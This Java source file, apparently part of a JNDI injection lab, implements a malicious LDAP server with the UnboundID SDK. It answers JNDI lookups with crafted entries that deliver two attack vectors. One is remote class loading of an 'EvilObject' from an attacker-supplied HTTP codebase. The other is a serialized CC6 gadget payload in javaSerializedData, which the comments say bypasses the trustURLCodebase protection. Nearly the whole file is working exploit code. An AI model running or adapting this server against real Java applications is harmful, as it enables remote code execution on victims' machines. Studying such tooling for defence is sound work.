package com.jndilab.attack;

import com.unboundid.ldap.listener.InMemoryDirectoryServer;
import com.unboundid.ldap.listener.InMemoryDirectoryServerConfig;
import com.unboundid.ldap.listener.InMemoryListenerConfig;
import com.unboundid.ldap.listener.interceptor.InMemoryInterceptedSearchResult;
import com.unboundid.ldap.listener.interceptor.InMemoryOperationInterceptor;
import com.unboundid.ldap.sdk.Entry;
import com.unboundid.ldap.sdk.LDAPResult;
import com.unboundid.ldap.sdk.ResultCode;

import java.net.InetAddress;

/**
 * LDAP attack server.
 *
 * Responds to JNDI LDAP lookup requests with crafted entries that
 * trigger either:
 *   (A) Remote class loading — if victim has
 *       com.sun.jndi.ldap.object.trustURLCodebase=true
 *   (B) Deserialization — works regardless of trustURLCodebase,
 *       via javaSerializedData attribute with CC6 gadget chain.
 *
 * Both modes are served simultaneously from the same LDAP port.
 */
public class LdapServer {

    private final int port;
    private final String httpUrl;
    private InMemoryDirectoryServer server;
    private byte[] serializedPayload;

    public LdapServer(int port, String httpUrl) {
        this.port = port;
        this.httpUrl = httpUrl;
    }

    public void setSerializedPayload(byte[] payload) {
        this.serializedPayload = payload;
    }

    public void start() throws Exception {
        InMemoryDirectoryServerConfig config =
                new InMemoryDirectoryServerConfig("dc=attacker,dc=com");
        config.setListenerConfigs(
                InMemoryListenerConfig.createLDAPConfig("ldap", port));
        config.addInMemoryOperationInterceptor(new JndiInterceptor());

        server = new InMemoryDirectoryServer(config);
        server.startListening();
        System.out.println("[LDAP] Attack server started on port " + port);
        System.out.println("[LDAP] Payload URL: ldap://localhost:" + port + "/" +
                "dc=attacker,dc=com");
    }

    public void stop() {
        if (server != null) {
            server.shutDown(true);
        }
    }

    private class JndiInterceptor extends InMemoryOperationInterceptor {

        @Override
        public void processSearchResult(InMemoryInterceptedSearchResult result) {
            String baseDn = result.getRequest().getBaseDN();
            System.out.println("[LDAP] Search request for: " + baseDn);

            // Build a JNDI Reference entry
            Entry entry = new Entry(baseDn);

            // objectClass must include javaNamingReference
            entry.addAttribute("objectClass", "javaNamingReference");
            entry.addAttribute("objectClass", "javaObject");
            entry.addAttribute("objectClass", "javaContainer");
            entry.addAttribute("objectClass", "top");

            // --- Mode A: Remote class loading ---
            entry.addAttribute("javaClassName", "EvilObject");
            entry.addAttribute("javaFactory", "EvilObject");
            entry.addAttribute("javaCodeBase", httpUrl);

            // --- Mode B: Deserialization (javaSerializedData) ---
            // Bypasses trustURLCodebase check.
            // The JNDI LDAP provider deserializes this attribute
            // IMMEDIATELY upon receiving the search result.
            if (serializedPayload != null) {
                entry.addAttribute("javaSerializedData", serializedPayload);
                System.out.println("[LDAP]   Including javaSerializedData (" +
                        serializedPayload.length + " bytes)");
            }

            try {
                result.sendSearchEntry(entry);
                result.setResult(new LDAPResult(
                        result.getMessageID(), ResultCode.SUCCESS));
                System.out.println("[LDAP]   Sent crafted entry with both attack vectors");
            } catch (Exception e) {
                System.err.println("[LDAP]   Error sending entry: " + e.getMessage());
                e.printStackTrace();
            }
        }
    }
}
